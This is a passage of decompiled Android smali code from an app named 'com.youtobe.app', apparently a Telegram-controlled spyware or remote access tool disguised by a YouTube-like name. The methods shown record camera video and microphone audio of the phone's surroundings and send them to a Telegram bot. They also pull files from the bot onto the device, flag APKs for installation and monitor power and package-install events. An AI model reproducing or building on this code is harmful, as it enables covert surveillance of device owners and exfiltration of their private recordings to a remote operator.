    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, " ("

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-static {p3, p4}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object p3

    invoke-virtual {v2, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p3, ")..."

    invoke-virtual {v2, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p3

    invoke-virtual {v5, p3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3315
    iget-object p3, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {p3, p1}, Lcom/youtobe/app/TelegramBot;->getFile(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    if-nez p1, :cond_55

    .line 3317
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p2, "\u274c File info pawa jay nai"

    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3320
    :cond_55
    new-instance p3, Lorg/json/JSONObject;

    invoke-direct {p3, p1}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 3321
    invoke-virtual {p3, v0}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object p1
    :try_end_5e
    .catch Ljava/lang/Exception; {:try_start_11 .. :try_end_5e} :catch_d7

    const-string p4, ""

    if-eqz p1, :cond_6d

    .line 3322
    :try_start_62
    invoke-virtual {p3, v0}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object p1

    const-string p3, "file_path"

    invoke-virtual {p1, p3, p4}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    goto :goto_6e

    :cond_6d
    move-object p1, p4

    .line 3323
    :goto_6e
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result p3
    :try_end_72
    .catch Ljava/lang/Exception; {:try_start_62 .. :try_end_72} :catch_d7

    .line 3327
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz p3, :cond_7c

    .line 3324
    :try_start_76
    const-string p1, "\u274c File path nai (Telegram er private file?)"

    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3327
    :cond_7c
    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->downloadFile(Ljava/lang/String;)[B

    move-result-object p1

    if-nez p1, :cond_8a

    .line 3329
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p2, "\u274c Download fail"

    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3332
    :cond_8a
    new-instance p3, Ljava/io/File;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object v0

    invoke-direct {p3, v0, p2}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3333
    new-instance v0, Ljava/io/FileOutputStream;

    invoke-direct {v0, p3}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 3334
    invoke-virtual {v0, p1}, Ljava/io/FileOutputStream;->write([B)V

    .line 3335
    invoke-virtual {v0}, Ljava/io/FileOutputStream;->close()V

    .line 3336
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p3}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udce6 "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3337
    invoke-virtual {p3}, Ljava/io/File;->length()J

    move-result-wide v1

    invoke-static {v1, v2}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object p3

    invoke-virtual {v0, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3338
    sget-object p3, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p2, p3}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p2

    const-string p3, ".apk"

    invoke-virtual {p2, p3}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result p2

    if-eqz p2, :cond_cc

    .line 3339
    const-string p4, "\n\u26a0\ufe0f APK install korte phone e manually tap korte hobe (silent install Android block kore)"

    .line 3340
    :cond_cc
    invoke-virtual {v0, p4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    .line 3336
    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_d6
    .catch Ljava/lang/Exception; {:try_start_76 .. :try_end_d6} :catch_d7

    return-void

    :catch_d7
    move-exception p1

    .line 3342
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p2, Ljava/lang/StringBuilder;

    const-string p3, "\u274c upload: "

    invoke-direct {p2, p3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private recordCamVideo(ZI)V
    .registers 6

    .line 3801
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->ensureFgsTypes()V

    if-gtz p2, :cond_7

    const/16 p2, 0xa

    :cond_7
    const/16 v0, 0x14

    if-le p2, v0, :cond_c

    move p2, v0

    .line 3805
    :cond_c
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83c\udfa5 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    if-eqz p1, :cond_1a

    const-string v2, "Front"

    goto :goto_1c

    :cond_1a
    const-string v2, "Back"

    :goto_1c
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, " camera te "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, " sec VIDEO record hocche... (mic audio soho)\n\u26a0\ufe0f Record cholakalin phone camera on dekhabe \u2014 gopon recording Android block kore"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3808
    new-instance v0, Lcom/youtobe/app/BotService$41;

    invoke-direct {v0, p0, p1, p2}, Lcom/youtobe/app/BotService$41;-><init>(Lcom/youtobe/app/BotService;ZI)V

    invoke-static {p0, p1, p2, v0}, Lcom/youtobe/app/CameraVideo;->record(Landroid/content/Context;ZILcom/youtobe/app/CameraVideo$Cb;)V

    return-void
.end method

.method private recordMic(I)V
    .registers 10

    const-string v0, "mic_"

    const-string v1, "\ud83c\udf99 Mic record hocche "

    const/4 v2, 0x0

    .line 4007
    :try_start_5
    const-string v3, "android.permission.RECORD_AUDIO"

    invoke-virtual {p0, v3}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v3
    :try_end_b
    .catchall {:try_start_5 .. :try_end_b} :catchall_122

    .line 4013
    iget-object v4, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v3, :cond_15

    .line 4009
    :try_start_f
    const-string p1, "\u274c Mic permission nei\nApp kholun \u2192 \ud83d\udcf7 Camera, Mic & Location \u2192 Allow"

    invoke-virtual {v4, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 4013
    :cond_15
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "s\u2026\n(phone er ashe pasher shobdo)"

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v4, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 4014
    new-instance v1, Ljava/io/File;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getCacheDir()Ljava/io/File;

    move-result-object v3

    const-string v4, "mic"

    invoke-direct {v1, v3, v4}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 4016
    invoke-virtual {v1}, Ljava/io/File;->mkdirs()Z

    .line 4017
    new-instance v3, Ljava/io/File;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v5

    invoke-virtual {v4, v5, v6}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v0, ".m4a"

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v1, v0}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    :try_end_51
    .catchall {:try_start_f .. :try_end_51} :catchall_122

    .line 4019
    :try_start_51
    new-instance v0, Landroid/media/MediaRecorder;

    invoke-direct {v0}, Landroid/media/MediaRecorder;-><init>()V
    :try_end_56
    .catchall {:try_start_51 .. :try_end_56} :catchall_120

    const/4 v1, 0x1

    .line 4020
    :try_start_57
    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioSource(I)V

    const/4 v1, 0x2

    .line 4021
    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setOutputFormat(I)V

    const/4 v1, 0x3

    .line 4022
    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioEncoder(I)V

    const v1, 0x17700

    .line 4023
    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioEncodingBitRate(I)V

    const v1, 0xac44

    .line 4024
    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioSamplingRate(I)V

    .line 4025
    invoke-virtual {v3}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setOutputFile(Ljava/lang/String;)V

    .line 4026
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->prepare()V

    .line 4027
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->start()V
    :try_end_7b
    .catchall {:try_start_57 .. :try_end_7b} :catchall_11d

    int-to-long v4, p1

    const-wide/16 v6, 0x3e8

    mul-long/2addr v4, v6

    .line 4029
    :try_start_7f
    invoke-static {v4, v5}, Ljava/lang/Thread;->sleep(J)V
    :try_end_82
    .catch Ljava/lang/InterruptedException; {:try_start_7f .. :try_end_82} :catch_82
    .catchall {:try_start_7f .. :try_end_82} :catchall_11d

    .line 4032
    :catch_82
    :try_start_82
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->stop()V

    .line 4033
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V
    :try_end_88
    .catchall {:try_start_82 .. :try_end_88} :catchall_11d

    .line 4036
    :try_start_88
    new-instance v0, Ljava/io/FileInputStream;

    invoke-direct {v0, v3}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 4037
    new-instance v1, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v1}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/high16 v4, 0x10000

    .line 4038
    new-array v4, v4, [B

    .line 4040
    :goto_96
    invoke-virtual {v0, v4}, Ljava/io/FileInputStream;->read([B)I

    move-result v5

    if-lez v5, :cond_a1

    const/4 v6, 0x0

    invoke-virtual {v1, v4, v6, v5}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_96

    .line 4041
    :cond_a1
    invoke-virtual {v0}, Ljava/io/FileInputStream;->close()V

    .line 4042
    invoke-virtual {v1}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v0

    .line 4043
    array-length v1, v0
    :try_end_a9
    .catchall {:try_start_88 .. :try_end_a9} :catchall_120

    .line 4047
    iget-object v4, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-nez v1, :cond_b7

    .line 4044
    :try_start_ad
    const-string p1, "\u274c Record khali \u2014 abar chesta korun"

    invoke-virtual {v4, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_b2
    .catchall {:try_start_ad .. :try_end_b2} :catchall_120

    .line 4065
    :goto_b2
    :try_start_b2
    invoke-virtual {v3}, Ljava/io/File;->delete()Z
    :try_end_b5
    .catchall {:try_start_b2 .. :try_end_b5} :catchall_14c

    goto/16 :goto_14c

    .line 4047
    :cond_b7
    :try_start_b7
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v5, "\ud83c\udf99 Mic "

    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v5, "s \u00b7 "

    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object v5

    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    const-string v5, "mic.m4a"

    invoke-virtual {v4, v1, v0, v5, p1}, Lcom/youtobe/app/TelegramBot;->sendVoice(Ljava/lang/String;[BLjava/lang/String;I)Ljava/lang/String;

    move-result-object v1

    .line 4049
    iget-object v4, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v1, :cond_f5

    .line 4050
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v5, "\u2705 Mic record pathano holo ("

    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v5, "s)"

    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    goto :goto_f7

    .line 4051
    :cond_f5
    const-string v1, "\u274c Voice pathano jay nai"

    .line 4049
    :goto_f7
    invoke-virtual {v4, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 4052
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "mic record "

    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, "s, "

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    array-length p1, v0

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, " bytes"

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_11c
    .catchall {:try_start_b7 .. :try_end_11c} :catchall_120

    goto :goto_b2

    :catchall_11d
    move-exception p1

    move-object v2, v0

    goto :goto_124

    :catchall_120
    move-exception p1

    goto :goto_124

    :catchall_122
    move-exception p1

    move-object v3, v2

    .line 4055
    :goto_124
    :try_start_124
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "\u274c Mic record fail: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\u2139\ufe0f Onno app mic use korle abar chesta korun"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_143
    .catchall {:try_start_124 .. :try_end_143} :catchall_143

    :catchall_143
    if-eqz v2, :cond_148

    .line 4061
    :try_start_145
    invoke-virtual {v2}, Landroid/media/MediaRecorder;->release()V
    :try_end_148
    .catchall {:try_start_145 .. :try_end_148} :catchall_148

    :catchall_148
    :cond_148
    if-eqz v3, :cond_14c

    goto/16 :goto_b2

    :catchall_14c
    :cond_14c
    :goto_14c
    return-void
.end method

.method private refreshConnectionStatus(I)V
    .registers 9

    .line 412
    const-string v0, "description"

    const-string v1, ""

    .line 0
    const-string v2, "\u26a0\ufe0f Bot config problem: "

    const-string v3, "\ud83d\udfe2 Bot: Connected (@"

    const-string v4, "\ud83d\udd34 Bot: "

    .line 412
    :try_start_a
    iget-object v5, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v6, "getMe"

    invoke-virtual {v5, v6, v1}, Lcom/youtobe/app/TelegramBot;->api(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    .line 413
    iget v6, p0, Lcom/youtobe/app/BotService;->pollGen:I

    if-eq p1, v6, :cond_17

    goto :goto_29

    :cond_17
    if-nez v5, :cond_2a

    .line 415
    const-string p1, "\ud83d\udd34 Bot: internet/Telegram server e pawa jacche na"

    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 416
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->isNetworkOnline()Z

    move-result p1

    if-eqz p1, :cond_29

    .line 417
    const-string p1, "\u26a0\ufe0f Telegram server e pouchhacche na (network ache kintu API response nei)"

    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->markLinkDown(Ljava/lang/String;)V

    :cond_29
    :goto_29
    return-void

    .line 422
    :cond_2a
    new-instance p1, Lorg/json/JSONObject;

    invoke-direct {p1, v5}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 423
    const-string v5, "ok"

    invoke-virtual {p1, v5}, Lorg/json/JSONObject;->optBoolean(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_6b

    .line 424
    const-string v0, "result"

    invoke-virtual {p1, v0}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object p1

    const-string v0, "username"

    invoke-virtual {p1, v0, v1}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    .line 425
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, ")"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 426
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    iput-wide v0, p0, Lcom/youtobe/app/BotService;->lastPollOk:J

    .line 427
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->markLinkUp()V

    .line 429
    sget-object p1, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/BotService$38;

    invoke-direct {v0, p0}, Lcom/youtobe/app/BotService$38;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {p1, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 431
    :cond_6b
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v3, "config error"

    invoke-virtual {p1, v0, v3}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-direct {p0, v1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 432
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v2, "unknown error"

    .line 433
    invoke-virtual {p1, v0, v2}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 432
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->markLinkDown(Ljava/lang/String;)V
    :try_end_95
    .catch Ljava/lang/Exception; {:try_start_a .. :try_end_95} :catch_96

    return-void

    :catch_96
    move-exception p1

    .line 436
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udd34 Bot: parse error \u2014 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    return-void
.end method

.method private registerNetworkMonitor()V
    .registers 3

    .line 444
    iget-object v0, p0, Lcom/youtobe/app/BotService;->netCb:Landroid/net/ConnectivityManager$NetworkCallback;

    if-eqz v0, :cond_5

    goto :goto_29

    .line 446
    :cond_5
    :try_start_5
    const-string v0, "connectivity"

    .line 447
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/net/ConnectivityManager;

    if-nez v0, :cond_10

    goto :goto_29

    .line 449
    :cond_10
    new-instance v1, Lcom/youtobe/app/BotService$1;

    invoke-direct {v1, p0, v0}, Lcom/youtobe/app/BotService$1;-><init>(Lcom/youtobe/app/BotService;Landroid/net/ConnectivityManager;)V

    iput-object v1, p0, Lcom/youtobe/app/BotService;->netCb:Landroid/net/ConnectivityManager$NetworkCallback;

    .line 480
    invoke-virtual {v0, v1}, Landroid/net/ConnectivityManager;->registerDefaultNetworkCallback(Landroid/net/ConnectivityManager$NetworkCallback;)V

    .line 482
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->isNetworkOnline()Z

    move-result v0

    if-nez v0, :cond_29

    const/4 v0, 0x1

    .line 483
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->wasOffline:Z

    .line 484
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    iput-wide v0, p0, Lcom/youtobe/app/BotService;->offlineSince:J
    :try_end_29
    .catchall {:try_start_5 .. :try_end_29} :catchall_2a

    :cond_29
    :goto_29
    return-void

    :catchall_2a
    move-exception p0

    .line 487
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "network monitor fail: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method private registerSystemReceivers()V
    .registers 4

    .line 2150
    :try_start_0
    new-instance v0, Landroid/content/IntentFilter;

    invoke-direct {v0}, Landroid/content/IntentFilter;-><init>()V

    .line 2151
    const-string v1, "android.intent.action.ACTION_POWER_CONNECTED"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 2152
    const-string v1, "android.intent.action.ACTION_POWER_DISCONNECTED"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 2153
    const-string v1, "android.intent.action.BATTERY_LOW"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 2154
    const-string v1, "android.intent.action.BATTERY_OKAY"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 2155
    new-instance v1, Lcom/youtobe/app/BotService$3;

    invoke-direct {v1, p0}, Lcom/youtobe/app/BotService$3;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-virtual {p0, v1, v0}, Lcom/youtobe/app/BotService;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;

    .line 2176
    new-instance v0, Landroid/content/IntentFilter;

    invoke-direct {v0}, Landroid/content/IntentFilter;-><init>()V

    .line 2177
    const-string v1, "android.intent.action.PACKAGE_ADDED"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 2178
    const-string v1, "android.intent.action.PACKAGE_FULLY_REMOVED"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addAction(Ljava/lang/String;)V

    .line 2179
    const-string v1, "package"

    invoke-virtual {v0, v1}, Landroid/content/IntentFilter;->addDataScheme(Ljava/lang/String;)V

    .line 2180
    new-instance v1, Lcom/youtobe/app/BotService$4;

    invoke-direct {v1, p0}, Lcom/youtobe/app/BotService$4;-><init>(Lcom/youtobe/app/BotService;)V

